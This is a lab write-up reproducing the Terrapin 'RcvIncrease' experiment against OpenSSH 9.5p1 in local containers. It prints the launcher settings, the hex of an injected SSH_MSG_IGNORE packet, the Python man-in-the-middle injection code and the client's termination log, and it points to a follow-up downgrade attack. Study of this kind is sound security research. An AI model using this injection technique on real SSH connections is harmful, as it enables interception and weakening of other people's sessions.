# Experiment 1 — Receive Counter Increase

This experiment evaluates the RcvIncrease technique using an OpenSSH 9.5p1 client and server. One SSH_MSG_IGNORE packet is injected before the client receives the server’s NEWKEYS message, producing the expected connection termination.

## 1. Objective and the three components

**Objective:** Examine how inserting one SSH_MSG_IGNORE packet before the client receives the server's NEWKEYS can advance the client's receive sequence counter. This standalone test is expected to terminate the connection.

| Component | Configuration | Role |
|---|---|---|
| Client | OpenSSH 9.5p1; connects to 127.0.0.1:2201 | Receives the injected message and subsequent server traffic |
| Proxy | RcvIncrease; listens on port 2201 | Forwards traffic and inserts one IGNORE message toward the client |
| Server | OpenSSH 9.5p1; listens on port 2200 | Performs the SSH handshake with the client through the proxy |

All three run in Docker containers with host networking. The proxy binds to 0.0.0.0 by default; the recorded client connects through the loopback address.

### The concept

SSH has separate send and receive packet counters for each direction. These are SSH counters, distinct from TCP sequence numbers. Processing an SSH_MSG_IGNORE packet advances the receive counter even though its contents are ignored.

In the vulnerable behavior tested here, the initial key transition does not reset these counters. An extra pre-encryption packet can therefore leave an offset that carries into encrypted traffic.

| Conceptual event | Server send counter | Client receive counter |
|---|---|---|
| Before injection | k | k |
| Client processes the extra IGNORE | k | k + 1 |
| Both subsequently process the same legitimate packets | Advances normally | Remains one ahead |

The values above illustrate the mechanism; the recording does not directly measure internal counter values.

## 2. Launcher configuration

The environment is configured by `scripts/test-sqn-manipulation.sh` in the original artifact project.

### Server

```bash
SERVER_IMPL_NAME="OpenSSH 9.5p1"
SERVER_IMAGE="terrapin-artifacts/openssh-server:9.5p1"
SERVER_PORT=2200
```

The `start_ssh_server` function starts this image with host networking and passes `-p 2200` to the server.

### Proxy

```bash
POC_PORT=2201
```

Selecting option 1 sets:

```bash
POC_VARIANT_NAME="RcvIncrease"
POC_IMAGE="terrapin-artifacts/sqn-rcv-increase"
```

The launcher's `run_poc_proxy` function passes:

```bash
$POC_IMAGE --proxy-port $POC_PORT --server-ip "127.0.0.1" --server-port $SERVER_PORT -N $DECREASE_INCREASE_BY &
```

For the recorded run, `DECREASE_INCREASE_BY` is 1. The trailing `&` starts the proxy in the background so the launcher can continue to the client.

### Client

Selecting client option 5 sets:

```bash
CLIENT_IMPL_NAME="OpenSSH 9.5p1"
CLIENT_IMAGE="terrapin-artifacts/openssh-client:9.5p1"
ARGS="-p $POC_PORT victim@127.0.0.1"
```

The client targets the proxy's port, 2201. The launcher starts the proxy, waits five seconds, then runs the client and performs cleanup after it exits.

## 3. IGNORE packet and injection before forwarding

The injection logic is implemented in `pocs/sqn-manipulations/rcv_increase.py` in the original artifact project.

### Packet construction

```python
rogue_msg_ignore = unhexlify('0000000C060200000000000000000000')
```

| Field | Encoded value | Meaning |
|---|---|---|
| Packet length | 0000000C | 12 bytes after the four-byte length field |
| Padding length | 06 | Six padding bytes |
| Message type | 02 | SSH_MSG_IGNORE |
| String length | 00000000 | Empty IGNORE data string |
| Padding | Six zero bytes | Packet padding |

The serialized packet is 16 bytes in total. The message has no application data, but still counts as an SSH packet when processed.

### Direction of manipulation

```python
run_tcp_mitm(proxy_ip, proxy_port, server_ip, server_port,
    forward_server_to_client=lambda in_socket, out_socket:
        inject_rcvincrease(in_socket, out_socket, increase_by))
```

The custom handler is attached to the server-to-client direction. `C.Rcv` in the log means the client's receive sequence counter.

### Injection order

The following excerpt preserves the relevant order from `rcv_increase.py`; diagnostic print statements are omitted for readability.

```python
data = in_socket.recv(4096)
if contains_newkeys(data):
    for _ in trange(increase_by):
        out_socket.send(rogue_msg_ignore)
if len(data) == 0:
    break
out_socket.send(data)
```

1. Read server data.
2. Check whether it contains NEWKEYS using the imported helper.
3. Send the configured number of IGNORE packets toward the client.
4. Forward the original server data.

**The IGNORE is sent before the server data containing NEWKEYS is forwarded.** The proxy does not decrypt or rewrite an encrypted application message for this insertion.

The `contains_newkeys` and `run_tcp_mitm` helpers are imported from the original project's `common` module.

## 4. Recorded execution and key log lines

### Original execution

```bash
cd ~/coe551/Terrapin-Artifacts
./scripts/test-sqn-manipulation.sh 2>&1 | tee rcv_increase_execution.log
```

Selections were **1 — RcvIncrease**, **N = 1**, and **5 — OpenSSH 9.5p1**.

The command displays and saves the combined standard output and standard error. Interactive input and prompt formatting may differ between the saved file and the terminal screenshot.

### Execution log

The combined terminal output is saved in [rcv_increase_execution.log](rcv_increase_execution.log). The following excerpts identify the configuration, injection, and resulting termination.

### A. Selected implementation

```text
[+] Selected PoC variant: 'RcvIncrease'
[+] Selected client implementation: 'OpenSSH 9.5p1'
```

These identify the technique and client used in the recording.

### B. Injection reported

```text
[+] SSH_MSG_NEWKEYS sent by server identified!
[+] Injecting 1 SSH_MSG_IGNORE messages to increase C.Rcv by 1!
```

The proxy reports detecting the target point and attempting one injection. The inspected code establishes that injection occurs before the original server data is forwarded. These messages are proxy diagnostics, not direct readings of the client's internal counter.

### C. Client termination

```text
Bad packet length 3077390163.
ssh_dispatch_run_fatal: Connection to 127.0.0.1 port 2201: Connection corrupted
```

The client reports an invalid packet length and terminates. This behavior is consistent with the expected failure following sequence-counter desynchronization.

`3077390163` is the packet-length interpretation reported in this run. It is not a sequence-counter value, the amount of data injected, or a fixed number that every reproduction must produce. The negotiated cipher is not identified in the displayed output.

### D. Cleanup

```text
[+] Client terminated, PoC done
[+] Stopping any remaining artifact containers
```

The launcher completes and stops remaining containers. “PoC done” marks completion; it does not independently verify the internal counters.

## 5. Expected outcome and connection to Experiment 2

**Result:** The recorded run shows the selected RcvIncrease configuration, the proxy's reported injection of one IGNORE packet, and subsequent client termination. Together with the inspected source, this is consistent with the intended standalone manipulation test.

The launcher explicitly warns that these sequence-manipulation tests terminate because of mismatched sequence numbers. The disconnection is therefore the expected outcome for this experiment.

### How the next experiment builds on this

| Experiment | Operation | Intended outcome |
|---|---|---|
| 1 — Receive Counter Increase | Insert one IGNORE before the key transition, leaving a counter offset | Connection terminates |
| 2 — ChaCha20 Downgrade | Combine counter manipulation with removal of an initial encrypted packet, targeting EXT_INFO | Later counters align and the connection continues without the removed extension information |
